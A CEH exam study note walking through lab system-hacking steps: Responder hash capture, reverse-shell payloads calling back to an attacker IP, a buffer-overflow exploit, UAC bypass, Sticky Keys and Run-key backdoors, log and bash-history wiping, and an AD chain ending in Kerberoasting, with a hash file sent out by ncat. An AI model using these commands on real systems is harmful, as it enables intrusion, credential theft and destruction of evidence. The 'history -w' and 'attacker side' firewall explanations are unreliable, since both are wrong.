---
tags:
  - CEH-v13
  - system-hacking
  - password-cracking
  - privilege-escalation
  - persistence
  - covering-tracks
  - active-directory
  - LLMNR-poisoning
  - responder
  - buffer-overflow
  - metasploit
  - msfvenom
  - kerberoasting
  - AS-REP-roasting
  - PowerView
  - CrackMapExec
  - post-exploitation
aliases:
  - CEH Module 6 - System Hacking
  - System Hacking CEH
date: 2026-06-18
---

# System Hacking

## Overview — The 4-Phase Methodology

System hacking follows a strict sequential lifecycle. Each phase depends on data gathered in the previous one:

```
Phase 1: GAINING ACCESS
  └── Password cracking, vulnerability exploitation, social engineering

Phase 2: ESCALATING PRIVILEGES
  └── Exploit OS/software bugs to move from user → admin → SYSTEM

Phase 3: MAINTAINING ACCESS
  └── Backdoors, keyloggers, persistence mechanisms, hiding files

Phase 4: CLEARING LOGS
  └── Wipe audit trails, bash history, event logs — avoid attribution
```

> [!important] Exam Tip
> CEH tests these four phases by name and in order. Know the sequence: **Gain → Escalate → Maintain → Clear**. This is the EC-Council system hacking lifecycle.

---

## Phase 1 — Gaining Access

### LLMNR/NBT-NS Poisoning with Responder

#### Theory

**LLMNR** (Link Local Multicast Name Resolution) and **NBT-NS** (NetBIOS Name Service) are Windows name resolution fallback mechanisms — used when DNS fails to resolve a hostname. Both are **enabled by default** in Windows.

**Attack flow:**
1. A victim machine on the network broadcasts an LLMNR/NBT-NS request (e.g., trying to reach `\\CEH-Tools`)
2. Attacker's machine (running Responder) intercepts the broadcast and **spoofs a response**, claiming to be the target server
3. Victim's machine connects to the attacker, sending **NTLMv2 challenge-response hashes** as part of the authentication handshake
4. Attacker captures the hash → cracks offline with John the Ripper or Hashcat

**Why it works:** LLMNR/NBT-NS are broadcast protocols with no verification — any machine on the network can respond.

> [!warning] Detection Risk
> Responder is noisy on the network. It responds to all LLMNR/NBT-NS queries. IDS systems can detect this easily. Effective primarily on internal networks with low monitoring.

#### Responder — Tool Details

- **Full name:** Responder (Responder.py)
- **Function:** LLMNR, NBT-NS, and MDNS poisoner
- **Default behavior:** Only responds to **File Server Service** requests (SMB)
- **Captured data:** OS version, client version, NTLM client IP, NTLM username, NTLMv2 password hash
- **Log location:** `/usr/share/responder/logs/`

```bash
# Run Responder on the network interface
sudo responder -I eth0

# -I : specifies the network interface
# Use ifconfig to identify the correct interface name
```

#### Cracking the Captured Hash

```bash
# Save captured hash to file
pluma hash.txt       # paste the NTLMv2 hash here, then save

# Crack with John the Ripper
john hash.txt
```

> [!important] Exam Tip
> Responder captures **NTLMv2 hashes**, not plaintext passwords. These must be cracked offline. John the Ripper and Hashcat are the two cracking tools used in CEH labs.

---

### Reverse Shells — Reverse Shell Generator

#### Concept

A **reverse shell** is a shell where the **target connects back to the attacker**, not the other way around. This bypasses inbound firewall rules on the attacker's side (the target initiates the outbound connection).

- **Bind shell:** Attacker connects TO the target — blocked by target-side firewalls
- **Reverse shell:** Target connects BACK to attacker — bypasses most outbound rules

#### Method 1: MSFVenom + Meterpreter (EXE Payload)

```bash
# Launch Reverse Shell Generator via Docker
docker run -d -p 80:80 reverse_shell_generator
# Access GUI at: http://localhost

# Generate Windows Meterpreter Staged Reverse TCP (x64) payload
# Use MSFVenom tab in the GUI — copy and paste the generated command:
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.1.13 LPORT=4444 -f exe -o reverse.exe
```

```bash
# Set up Metasploit listener
msfconsole
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 10.10.1.13
set LPORT 4444
run
```

```bash
# After session opens — useful Meterpreter commands
getuid          # display current user context
sysinfo         # OS, computer name, domain
```

#### Method 2: HoaxShell (PowerShell-based)

**HoaxShell** generates a **PowerShell IEX** (Invoke-Expression) payload that executes in memory — no binary dropped on disk. Harder to detect by AV.

```bash
# In Reverse Shell Generator GUI → HoaxShell tab
# Select: PowerShell IEX
# Set port to 444
# Copy generated payload → save as shell.ps1

# Set up hoaxshell listener (copied from GUI)
# Run listener command from terminal
```

```powershell
# On victim machine (run as Administrator):
cd C:\Users\Admin\Desktop\
.\shell.ps1
```

```bash
# Verify shell on attacker side
whoami
```

> [!important] Exam Tip
> HoaxShell creates a **fileless / in-memory PowerShell shell**. The payload is a `.ps1` script — no compiled binary required. This distinguishes it from standard msfvenom EXE payloads.

---

### Buffer Overflow Attack

#### Concept

A **buffer overflow** occurs when more data is written to a buffer than it can hold, overwriting adjacent memory including the **EIP (Instruction Pointer)** register. By controlling EIP, an attacker can redirect execution to injected shellcode.

**Target register: EIP** — controls where the CPU executes next. Overwrite it with the address of your shellcode → code execution.

#### Full Exploitation Methodology (7 Steps)

**Tools used:**
- **vulnserver.exe** — intentionally vulnerable TCP server (port 9999)
- **Immunity Debugger** — Windows debugger, monitors register state
- **generic_send_tcp** — spike testing tool
- **mona.py** — Immunity Debugger plugin for exploit development
- **msfvenom** — shellcode generator
- **Netcat** — listener for reverse shell

---

**Step 1 — Identify the Vulnerable Function (Spiking)**

Spike templates define the protocol format for communicating with the target server. Test each function to see which one crashes the process.

```bash
# Connect and enumerate the server's commands first
nc -nv 10.10.1.11 9999
# Type HELP to list valid commands
```

```
# Create a spike template for the STATS function (stats.spk)
s_readline();
s_string("STATS ");
s_string_variable("0");
```

```bash
# Send spike to STATS function
generic_send_tcp 10.10.1.11 9999 stats.spk 0 0
# SKIPVAR=0, SKIPSTR=0
# If Immunity Debugger stays "Running" → STATS is NOT vulnerable
```

```
# Create spike template for TRUN function (trun.spk)
s_readline();
s_string("TRUN ");
s_string_variable("0");
```

```bash
generic_send_tcp 10.10.1.11 9999 trun.spk 0 0
# If Immunity Debugger changes to "Paused" → TRUN IS VULNERABLE
# EAX, ESP, EBP, EIP all overwritten with "A" (0x41414141)
```

> [!important] Key Concept
> When EIP shows `41414141` (hex for "AAAA"), you have confirmed EIP control is possible. The TRUN function is the vulnerable function in vulnserver.

---

**Step 2 — Fuzzing (Determine Crash Size)**

Fuzzing sends increasing amounts of data to determine approximately how many bytes cause the crash.

```python
# fuzz.py sends a growing buffer in a while loop
# Run: ./fuzz.py
# Goal: find approximate byte count where the server crashes
# Result in lab: crashes at ~10200 bytes (EIP NOT yet controlled — just finding the ballpark)
```

```bash
chmod +x fuzz.py
./fuzz.py
# Note the byte count when crash occurs
```

---

**Step 3 — Find the Exact EIP Offset (Pattern Create)**

Send a unique non-repeating pattern to determine the exact byte offset at which EIP is overwritten.

```bash
# Generate a unique cyclic pattern (use nearest even number above crash size)
/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 10400
# Copy the output → paste into findoff.py as the offset value
```

```bash
chmod +x findoff.py
./findoff.py
# Immunity Debugger will show EIP overwritten with a unique 4-byte value
# Note down this value (e.g., 386F4337)
```

```bash
# Calculate the exact offset
/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -l 10400 -q 386F4337
# Result: exact match at offset 2003
# This means EIP is overwritten starting at byte 2003
```

---

**Step 4 — Confirm EIP Control (Overwrite Test)**

```bash
chmod +x overwrite.py
./overwrite.py
# overwrite.py sends: [2003 x "A"] + [4 x "B"] + [remaining "C"s]
# In Immunity Debugger: EIP should show 42424242 (BBBB)
# This confirms you control EIP precisely
```

---

**Step 5 — Identify Bad Characters**

Bad characters (e.g., `\x00` null byte) truncate shellcode. Run the bad characters test to find which bytes corrupt the payload.

```bash
chmod +x badchars.py
./badchars.py
# In Immunity Debugger: right-click ESP register → Follow in Dump
# Inspect the hex dump — look for missing or corrupted bytes
# \x00 is always a bad char (null byte terminates strings)
```

---

**Step 6 — Find a JMP ESP Instruction in an Unprotected Module**

Instead of hardcoding a memory address (which changes with ASLR), find a stable `JMP ESP` instruction inside a DLL with **no memory protections**.

```
# In Immunity Debugger text field:
!mona modules
# Identifies modules — look for one with all protections set to False
# Lab result: essfunc.dll has NO memory protection
```

```bash
# Convert JMP ESP to hex opcodes
python3 /home/attacker/converter.py
# Input: JMP ESP
# Output: ffe4
```

```
# In Immunity Debugger — find the JMP ESP address inside essfunc.dll
!mona find -s "\xff\xe4" -m essfunc.dll
# Result: return address = 0x625011af
```

```bash
# In jump.py: set retn = "\xaf\x11\x50\x62"   (little-endian)
chmod +x jump.py
./jump.py
# In Immunity Debugger: EIP should now show 625011af
# You have redirected execution to JMP ESP in essfunc.dll
```

> [!important] Exam Tip
> **Little-endian format:** memory addresses must be written in reverse byte order in the payload. `0x625011af` becomes `\xaf\x11\x50\x62`.

---

**Step 7 — Generate Shellcode and Get Shell**

```bash
# Generate reverse shell shellcode with msfvenom
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.1.13 LPORT=4444 EXITFUNC=thread -f c -a x86 -b "\x00"
# -p: payload (stageless reverse TCP shell)
# EXITFUNC=thread: clean exit without crashing the whole process
# -f c: output as C-formatted array
# -a x86: 32-bit architecture (vulnserver is 32-bit)
# -b "\x00": exclude null byte bad character

# Paste shellcode into shellcode.py (overflow variable)
# Prefix each line with b"" to convert strings to bytes
```

```bash
# Start listener
nc -nvlp 4444

# Send the exploit
chmod +x shellcode.py
./shellcode.py

# Shell established — verify:
whoami
```

> [!important] Buffer Overflow Summary — Step Order for Exam
> 1. **Spiking** — find the vulnerable function
> 2. **Fuzzing** — find approximate crash size
> 3. **Pattern Create** → **Pattern Offset** — find exact EIP offset
> 4. **Overwrite test** — confirm EIP control
> 5. **Bad characters** — identify bytes to exclude from shellcode
> 6. **Find module** (`!mona modules`) → **Find JMP ESP** (`!mona find`)
> 7. **Shellcode generation** (msfvenom) → **Get shell** (netcat listener)

---

## Phase 2 — Privilege Escalation

### Types of Privilege Escalation

| Type | Description |
|---|---|
| **Horizontal** | Move laterally — access another user's resources at the same privilege level |
| **Vertical** | Move upward — escalate from standard user → administrator → SYSTEM |

### UAC Bypass + Sticky Keys Exploitation

#### UAC Bypass (bypassuac_fodhelper)

**UAC (User Account Control)** is a Windows security feature that requires elevation confirmation for privileged operations. UAC bypass exploits registry or system misconfigurations to silently gain elevated privileges.

```bash
# Generate initial payload
msfvenom -p windows/meterpreter/reverse_tcp lhost=10.10.1.13 lport=444 -f exe > /home/attacker/Desktop/Windows.exe

# Host it on Apache
mkdir /var/www/html/share
chmod -R 755 /var/www/html/share
chown -R www-data:www-data /var/www/html/share
cp /home/attacker/Desktop/Windows.exe /var/www/html/share/
service apache2 start
```

```bash
# Set up initial Meterpreter listener
msfconsole
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set lhost 10.10.1.13
set lport 444
run
```

```bash
# After victim executes Windows.exe → session opens
sysinfo          # OS info, domain name
getuid           # current user context (likely non-admin)
background       # push session to background

# Bypass UAC via FodHelper Registry Key
use exploit/windows/local/bypassuac_fodhelper
set session 1
set LHOST 10.10.1.13
set TARGET 0     # 0 = default exploit target
exploit
```

```bash
# Elevate to SYSTEM
getsystem -t 1
getuid           # should now show NT AUTHORITY\SYSTEM
```

> [!important] Exam Tip
> Two UAC bypass modules appear in CEH labs:
> - `bypassuac_fodhelper` — exploits FodHelper Registry Key (Lab 2)
> - `bypassuac_silentcleanup` — exploits SilentCleanup task in Windows Task Scheduler (Lab 3)

#### Sticky Keys Exploitation

**Sticky Keys** is a Windows accessibility feature (press Shift × 5 to enable) that runs `sethc.exe` on the lock screen — **before any user logs in** — with SYSTEM privileges.

**Attack:** Replace `sethc.exe` with `cmd.exe`. When Shift is pressed 5 times on the lock screen, a SYSTEM-level command prompt opens without authentication.

```bash
# Use Metasploit's sticky_keys post module (requires existing SYSTEM session)
background
use post/windows/manage/sticky_keys
sessions -i *      # list sessions
set session 2      # use the SYSTEM-privileged session
exploit
```

**Result:** On the lock screen of any user account, pressing Shift × 5 opens `cmd.exe` as SYSTEM — full unauthorized privileged access without credentials.

> [!important] Exam Tip
> Sticky Keys is a **post-exploitation persistence technique** that creates a SYSTEM-level backdoor accessible from the Windows **lock screen** — no credentials required. This is a physical/RDP access scenario.

---

## Phase 3 — Maintaining Access

### Remote Code Execution Techniques

| Technique | Description |
|---|---|
| **Exploitation for Client Execution** | Deliver and execute exploit payload on target |
| **Scheduled Task** | Register malicious task via `schtasks` / Metasploit |
| **Service Execution** | Install a malicious Windows service |

### System Monitoring & Surveillance — ReFOG

**ReFOG Personal Monitor** is a commercial keylogger/surveillance tool. Installed silently on a target, it records:
- Keystrokes
- Application usage
- Website visits
- Screenshots (periodic)

Data is accessible via a cloud dashboard (`login.refog.com`). From a defender's perspective, this is **spyware** — from a red team's perspective, used for post-exploitation intelligence gathering.

---

### Persistence via Registry Run Keys

#### Concept

The **Run** and **RunOnce** registry keys cause specified programs to execute automatically on **every user login**. An attacker who can write to these keys (requires admin/SYSTEM) achieves persistent access.

**Key paths:**
- `HKLM\Software\Microsoft\Windows\CurrentVersion\Run` — runs for ALL users (machine-wide)
- `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` — runs for current user only
- `RunOnce` variants — run once then delete the entry

#### Exploitation Workflow

```bash
# Generate initial access payload
msfvenom -p windows/meterpreter/reverse_tcp lhost=10.10.1.13 lport=444 -f exe > /home/attacker/Desktop/Test.exe

# Generate persistence payload (different port)
msfvenom -p windows/meterpreter/reverse_tcp lhost=10.10.1.13 lport=4444 -f exe > /home/attacker/Desktop/registry.exe

# Host both files
cp /home/attacker/Desktop/Test.exe /var/www/html/share/
cp /home/attacker/Desktop/registry.exe /var/www/html/share/
service apache2 start
```

```bash
# After gaining initial session and bypassing UAC (bypassuac_silentcleanup):
getsystem -t 1   # escalate to SYSTEM
shell            # drop to Windows shell

# Add registry.exe to the Run key (runs at every login)
reg add HKLM\Software\Microsoft\Windows\CurrentVersion\Run /v backdoor /t REG_EXPAND_SZ /d "C:\Users\Admin\Downloads\registry.exe"
```

```bash
# Set up second listener for the persistence payload (port 4444)
msfconsole
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set lhost 10.10.1.13
set lport 4444
exploit

# After victim restarts → registry.exe auto-runs → new session opens automatically
getuid   # admin privileges maintained
```

> [!important] Exam Tip
> `REG_EXPAND_SZ` is used for paths that contain environment variables (e.g., `%USERPROFILE%`). Regular string paths can also use `REG_SZ`. The registry key is under `HKLM` (machine-wide, all users) vs `HKCU` (current user only).

---

## Phase 4 — Clearing Logs

### Why Clear Logs?

- Avoid detection by sysadmins reviewing audit trails
- Prevent forensic investigators from tracing the intrusion
- Remove evidence of privilege escalation, tool execution, and network connections

### Windows Log Clearing

#### Tool 1: Clear_Event_Viewer_Logs.bat

A BAT script that wipes **Security, System, and Application** event logs in one run. Execute as Administrator.

```
# Usage: right-click → Run as administrator
Clear_Event_Viewer_Logs.bat
```

#### Tool 2: wevtutil (Built-in Windows Utility)

`wevtutil` is a built-in Windows command-line tool for managing event logs.

```cmd
# List all event log names
wevtutil el

# Clear a specific log (el = enum-logs, cl = clear-log)
wevtutil cl system
wevtutil cl application
wevtutil cl security

# Flag reference:
# el | enum-logs  → list all log names
# cl | clear-log  → clear a specific log
```

#### Tool 3: Cipher.exe (Secure File Deletion)

`Cipher.exe` is a Windows built-in that **overwrites free disk space** (deleted files) with three passes:
1. All zeroes (`0x00`)
2. All 255s (`0xFF`)
3. Random bytes

This **prevents forensic recovery** of deleted files (tools like Recuva, Autopsy cannot recover overwritten data).

```cmd
# Overwrite all deleted files in a specific location
cipher /w:C:\

# Can target a drive, folder, or specific file path
# Time depends on drive size
```

> [!important] Exam Tip
> `Cipher /w` does NOT encrypt live files — it only overwrites **free/deleted space** to prevent recovery. Know this distinction. It's the `/w` (wipe) flag, not `/e` (encrypt).

---

### Linux Log Clearing (BASH Shell)

The BASH shell records all commands in `~/.bash_history`. Investigators can use this to reconstruct an attacker's actions.

```bash
# Method 1: Disable history for current session (set size to 0)
export HISTSIZE=0
# HISTSIZE controls number of commands saved — 0 means nothing is saved

# Method 2: Clear history in memory (but file may still exist)
history -c

# Method 3: Delete only current shell's history (other shells unaffected)
history -w

# Method 4: Shred the history file (overwrite content, make unreadable)
shred ~/.bash_history

# Verify the shredded file (should show garbage)
more ~/.bash_history

# BEST METHOD — All-in-one command (shred + delete + clear + exit)
shred ~/.bash_history && cat /dev/null > .bash_history && history -c && exit
```

**What the one-liner does, step by step:**
1. `shred ~/.bash_history` — overwrites file content with random data
2. `cat /dev/null > .bash_history` — truncates the file to zero bytes
3. `history -c` — clears in-memory history
4. `exit` — closes the shell (removes any trace of this command itself)

> [!important] Exam Tip
> The `export HISTSIZE=0` command **disables** history saving for the session. The `shred` command **destroys** the existing file. Know the difference — disabling prevents future recording; shredding removes existing evidence.

---

## Active Directory (AD) Attacks

### Overview of AD Attack Chain

```
Recon (Nmap)
  └── Identify DC: port 88 (Kerberos) + port 389 (LDAP)
        └── AS-REP Roasting (GetNPUsers.py)
              └── Crack hash (John the Ripper) → cupcake
                    └── Password Spraying (CrackMapExec)
                          └── Find users with same password (Mark @ 10.10.1.40)
                                └── RDP Access → PowerView Enumeration
                                      └── Discover SQL_srv user with SPNs
                                            └── Hydra brute force MSSQL
                                                  └── xp_cmdshell exploitation (Metasploit)
                                                        └── WinPEAS → Unquoted Service Path
                                                              └── Kerberoasting (Rubeus)
                                                                    └── Crack DC-Admin hash (Hashcat)
```

---

### Task 1 — Identify DC with Nmap

**DC identification markers:**
- Port **88/TCP** open (`kerberos-sec`) — Kerberos Key Distribution Center
- Port **389/TCP** open (`ldap`) — LDAP Active Directory

```bash
# Broad subnet scan to identify DC
nmap 10.10.1.0/24

# Detailed scan of confirmed DC IP
nmap -A -sC -sV 10.10.1.22
# -A: aggressive (OS, version, scripts, traceroute)
# -sC: default scripts
# -sV: service/version detection
# Output reveals domain name: CEH.com
```

---

### Task 2 — AS-REP Roasting

#### Theory

**AS-REP Roasting** targets accounts with the `DONT_REQ_PREAUTH` flag set in AD. Normally, Kerberos requires pre-authentication (user must prove identity before receiving a TGT). Accounts with this flag disabled allow **anyone** to request an AS-REP (Authentication Service Reply) without providing a password.

The AS-REP is **encrypted with the user's password hash** — the attacker captures it and cracks it offline.

```bash
# Navigate to Impacket examples
cd impacket/examples/

# Request AS-REP for all users in users.txt — no password needed
python3 GetNPUsers.py CEH.com/ -no-pass -usersfile /root/ADtools/users.txt -dc-ip 10.10.1.22

# Flag reference:
# CEH.com/       : target domain
# -no-pass       : request without authentication (exploits DONT_REQ_PREAUTH)
# -usersfile     : list of usernames to test
# -dc-ip         : IP of the Domain Controller
```

```bash
# Save captured hash to file
echo '[PASTE_HASH_HERE]' > joshuahash.txt

# Crack with John the Ripper
john --wordlist=/root/ADtools/rockyou.txt joshuahash.txt
# Result: Joshua's password = cupcake
```

> [!important] Exam Tip
> AS-REP Roasting works ONLY against accounts with **DONT_REQUIRE_PREAUTH** set. This is often misconfigured for service accounts or legacy accounts. The hash format is Kerberos AS-REP (`$krb5asrep$23$...`).

---

### Task 3 — Password Spraying with CrackMapExec

**Password spraying** tests one known password against MANY user accounts to avoid lockout (vs brute force which tests many passwords against one account).

```bash
# Spray "cupcake" across all users on the subnet via RDP
cme rdp 10.10.1.0/24 -u /root/ADtools/users.txt -p "cupcake"

# Flag reference:
# rdp          : target the RDP service
# 10.10.1.0/24 : entire subnet
# -u           : path to usernames file
# -p           : single password to spray

# Result: user Mark on 10.10.1.40 also uses password "cupcake"
```

```bash
# Connect via RDP using Remmina (GUI) or xfreerdp (CLI)
# Target: 10.10.1.40 | Username: Mark | Password: cupcake
```

---

### Task 4 — Post-Enumeration with PowerView

**PowerView** is a PowerShell-based AD enumeration tool (part of PowerSploit). Runs entirely in memory — no binary to disk.

```powershell
# Enable script execution bypass
powershell -EP Bypass

# Load PowerView
. .\PowerView.ps1

# Key enumeration commands
Get-NetComputer    # All computer objects in the domain — maps network targets
Get-NetGroup       # All groups — identifies privileged group memberships
Get-NetUser        # All users — usernames, group memberships, SPNs
```

**Additional PowerView commands (reference):**

| Command | Purpose |
|---|---|
| `Get-NetOU` | List all Organizational Units |
| `Get-NetSession` | Active sessions on domain |
| `Get-NetLoggedon` | Currently logged-on users |
| `Get-NetDomainTrust` | Domain trust relationships |
| `Get-ObjectACL` | ACL entries for a specific object |
| `Find-InterestingDomainAcl` | Find interesting/exploitable ACLs |
| `Get-NetSPN` | Service Principal Names (important for Kerberoasting) |
| `Invoke-ShareFinder` | Discover shared folders |
| `Invoke-UserHunter` | Find where Domain Admins are logged in |
| `Invoke-CheckLocalAdminAccess` | Check local admin rights on machines |

> [!important] Exam Tip
> PowerView is often used to identify **SPN-linked accounts** (via `Get-NetSPN` or `Get-NetUser`). SPNs mark service accounts — which are Kerberoasting targets. In this lab, `SQL_srv` is identified as having high privileges + SPN.

---

### Task 5 — MSSQL Service Attack (xp_cmdshell)

**xp_cmdshell** is a SQL Server stored procedure that allows execution of OS-level commands directly from SQL queries. When enabled, it gives an attacker OS-level code execution from within SQL Server.

```bash
# Brute force MSSQL password for SQL_srv (discovered via PowerView)
# Target: 10.10.1.30, port 1433
pluma user.txt    # save SQL_srv as username
hydra -L user.txt -P /root/ADtools/rockyou.txt 10.10.1.30 mssql
# Result: SQL_srv : batman
```

```bash
# Connect to MSSQL using Impacket's mssqlclient.py
python3 /root/impacket/examples/mssqlclient.py CEH.com/SQL_srv:batman@10.10.1.30 -port 1433
```

```sql
-- Check if xp_cmdshell is enabled
SELECT name, CONVERT(INT, ISNULL(value, value_in_use)) AS IsConfigured 
FROM sys.configurations 
WHERE name='xp_cmdshell';
-- Returns 1 = enabled (exploitable)
```

```bash
# Exploit via Metasploit
msfconsole
use exploit/windows/mssql/mssql_payload
set RHOST 10.10.1.30
set USERNAME SQL_srv
set PASSWORD batman
set DATABASE master
exploit
# Result: Meterpreter session as $sqlexpress (SQL service account)
shell
whoami
```

> [!important] Exam Tip
> `xp_cmdshell` enabled on SQL Server = **OS command execution from SQL**. This is a critical misconfiguration. Disable it in production: `sp_configure 'xp_cmdshell', 0; RECONFIGURE;`

---

### Task 6 — Privilege Escalation with WinPEAS + Unquoted Service Path

**WinPEAS** (Windows Privilege Escalation Awesome Script) is an automated enumeration script that identifies privilege escalation vectors including:
- Unquoted service paths
- Misconfigured service permissions
- Weak registry permissions
- Stored credentials
- AlwaysInstallElevated

**Unquoted Service Path Vulnerability:** When a Windows service path contains **spaces but no quotes**, Windows tries each segment as a potential executable path. An attacker who can write to an earlier path segment can place a malicious binary that executes as SYSTEM when the service starts.

```
# Vulnerable path example:
C:\Program Files\CEH Services\file.exe
# Windows tries: C:\Program.exe, then C:\Program Files\CEH.exe, then the real path
# An attacker places malicious C:\Program Files\CEH.exe → executes with service privileges
```

```bash
# Upload WinPEAS to victim (from Meterpreter shell)
cd C:\Users\Public\Downloads
powershell
wget http://10.10.1.13:8000/winPEASx64.exe -o winpeas.exe
./winpeas.exe

# WinPEAS identifies: C:\Program Files\CEH Services\file.exe (unquoted, writable)
```

```bash
# Generate reverse shell payload named file.exe
msfvenom -p windows/shell_reverse_tcp lhost=10.10.1.13 lport=8888 -f exe > /root/ADtools/file.exe

# Replace legitimate file.exe with malicious payload
cd "C:\Program Files\CEH Services"
move file.exe file.bak
wget http://10.10.1.13:8000/file.exe -o file.exe

# Start listener
nc -nvlp 8888

# Victim restarts service/machine → file.exe executes → privileged reverse shell
whoami   # NT AUTHORITY\SYSTEM or service account with elevated privileges
```

---

### Task 7 — Kerberoasting with Rubeus

#### Theory

**Kerberoasting** targets **service accounts** with SPNs (Service Principal Names). Any authenticated domain user can request a **Kerberos Service Ticket (TGS)** for any SPN — the ticket is encrypted with the **service account's NTLM hash**. Capture it → crack offline.

- **Difference from AS-REP Roasting:**
  - AS-REP Roasting: no auth needed, targets `DONT_REQ_PREAUTH` accounts
  - Kerberoasting: requires domain auth, targets **SPN-linked service accounts**

```cmd
# On victim machine (via netcat/PowerShell shell)
# Download Rubeus
wget http://10.10.1.13:8000/Rubeus.exe -o rubeus.exe
wget http://10.10.1.13:8000/ncat.exe -o ncat.exe

# Perform Kerberoasting — dump all TGS hashes to file
rubeus.exe kerberoast /outfile:hash.txt
# Captures encrypted TGS for DC-Admin (high-value target)
```

```bash
# Transfer hash file to attacker via netcat
# Attacker side:
nc -lvp 9999 > hash.txt

# Victim side:
ncat.exe -w 3 10.10.1.13 9999 < hash.txt
```

```bash
# Crack Kerberos TGS hash with Hashcat
hashcat -m 13100 --force -a 0 hash.txt /root/ADtools/rockyou.txt

# Flag reference:
# -m 13100 : Kerberos 5 TGS-REP etype 23 (RC4-HMAC) hash format
# --force  : ignore compatibility warnings
# -a 0     : straight/dictionary attack mode
# Result: DC-Admin password = advanced!
```

> [!important] Exam Tip
> Kerberoasting hash type in Hashcat is **`-m 13100`** (Kerberos 5 TGS-REP etype 23). AS-REP hash type is **`-m 18200`** (Kerberos 5 AS-REP etype 23). Know both for exam.

---

## Exam Cheatsheet

### System Hacking 4 Phases

| Phase | Goal | Key Techniques |
|---|---|---|
| **Gain Access** | Enter the system | Password cracking, LLMNR poisoning, buffer overflow, reverse shells |
| **Escalate Privileges** | Gain admin/SYSTEM | UAC bypass, sticky keys, token impersonation |
| **Maintain Access** | Stay in the system | Registry persistence, keyloggers, backdoors |
| **Clear Logs** | Avoid detection | wevtutil, cipher /w, shred, HISTSIZE=0 |

---

### Responder

| Detail | Value |
|---|---|
| Attack type | LLMNR/NBT-NS poisoning |
| Captured data | NTLMv2 hash |
| Log location | `/usr/share/responder/logs/` |
| Interface flag | `-I eth0` |
| Crack tool | `john hash.txt` |

---

### Buffer Overflow — Step Order

| Step | Tool / Command | What It Does |
|---|---|---|
| Spiking | `generic_send_tcp` + `.spk` template | Identifies vulnerable function |
| Fuzzing | `fuzz.py` | Finds approximate crash byte count |
| Pattern Create | `pattern_create.rb -l <size>` | Generates unique cyclic pattern |
| Pattern Offset | `pattern_offset.rb -l <size> -q <EIP_value>` | Calculates exact EIP offset |
| Overwrite Test | `overwrite.py` | Confirms EIP control |
| Bad Chars | `badchars.py` → Follow ESP in Dump | Identifies bytes that corrupt shellcode |
| Find Module | `!mona modules` | Finds DLL with no memory protection |
| Find JMP ESP | `!mona find -s "\xff\xe4" -m <dll>` | Returns address of JMP ESP instruction |
| Shellcode | `msfvenom -p windows/shell_reverse_tcp ... -b "\x00"` | Generates payload |
| Shell | `nc -nvlp 4444` + `./shellcode.py` | Establishes reverse shell |

---

### Privilege Escalation

| Technique | Module | Notes |
|---|---|---|
| UAC bypass (FodHelper) | `exploit/windows/local/bypassuac_fodhelper` | Lab 2 |
| UAC bypass (SilentCleanup) | `exploit/windows/local/bypassuac_silentcleanup` | Lab 3 |
| Elevate to SYSTEM | `getsystem -t 1` | After UAC bypass |
| Sticky Keys backdoor | `post/windows/manage/sticky_keys` | Lock screen → SYSTEM shell, Shift × 5 |

---

### Log Clearing

| Platform | Tool / Command | Purpose |
|---|---|---|
| Windows | `Clear_Event_Viewer_Logs.bat` | Clears all event logs via BAT |
| Windows | `wevtutil el` | List all event log names |
| Windows | `wevtutil cl system` | Clear system log |
| Windows | `cipher /w:C:\` | Overwrite deleted files (3-pass) |
| Linux | `export HISTSIZE=0` | Disable bash history for session |
| Linux | `history -c` | Clear in-memory history |
| Linux | `history -w` | Delete current shell's history file |
| Linux | `shred ~/.bash_history` | Overwrite file content (unreadable) |
| Linux | `shred ~/.bash_history && cat /dev/null > .bash_history && history -c && exit` | All-in-one wipe + exit |

---

### Active Directory Attack Chain

| Step | Tool | Command / Key Detail |
|---|---|---|
| DC discovery | Nmap | Port 88 (Kerberos) + 389 (LDAP) = DC |
| Full DC scan | Nmap | `nmap -A -sC -sV <DC_IP>` → reveals domain name |
| AS-REP Roasting | GetNPUsers.py | `python3 GetNPUsers.py DOMAIN/ -no-pass -usersfile users.txt -dc-ip <DC>` |
| Hash cracking | John the Ripper | `john --wordlist=rockyou.txt joshuahash.txt` |
| Password spray | CrackMapExec | `cme rdp 10.10.1.0/24 -u users.txt -p "cupcake"` |
| AD enumeration | PowerView | `Get-NetUser`, `Get-NetGroup`, `Get-NetComputer`, `Get-NetSPN` |
| MSSQL brute force | Hydra | `hydra -L user.txt -P rockyou.txt <IP> mssql` |
| MSSQL access | mssqlclient.py | `python3 mssqlclient.py DOMAIN/user:pass@IP -port 1433` |
| MSSQL exploit | Metasploit | `exploit/windows/mssql/mssql_payload` |
| PE enumeration | WinPEAS | `./winpeas.exe` → looks for unquoted service paths |
| Kerberoasting | Rubeus | `rubeus.exe kerberoast /outfile:hash.txt` |
| TGS hash crack | Hashcat | `hashcat -m 13100 --force -a 0 hash.txt rockyou.txt` |

---

### Key Hash Types for Hashcat

| Hash | `-m` Value | Algorithm | Source |
|---|---|---|---|
| NTLMv2 | 5600 | Net-NTLMv2 | Responder capture |
| Kerberos AS-REP | 18200 | Kerberos 5 AS-REP etype 23 | AS-REP Roasting |
| Kerberos TGS | **13100** | Kerberos 5 TGS-REP etype 23 | Kerberoasting |

---

### Critical Distinctions (Exam Traps)

- **Reverse shell vs Bind shell:** Reverse = target calls back to attacker. Bind = attacker connects to target. Reverse bypasses inbound firewalls on attacker side.
- **HoaxShell vs MSFVenom EXE:** HoaxShell = PowerShell script, in-memory, fileless. MSFVenom EXE = binary written to disk.
- **AS-REP Roasting vs Kerberoasting:** AS-REP = no auth needed, `DONT_REQ_PREAUTH` accounts. Kerberoast = requires domain auth, SPN-linked accounts.
- **Horizontal vs Vertical privilege escalation:** Horizontal = same level, different user. Vertical = lower level → higher level.
- **HISTSIZE=0 vs shred:** HISTSIZE=0 prevents new commands from being saved. `shred` destroys the existing history file.
- **cipher /w vs /e:** `/w` = wipe free space (anti-recovery). `/e` = encrypt files. Completely different functions.
- **Run vs RunOnce registry keys:** `Run` = executes every login. `RunOnce` = executes once then deletes the entry.
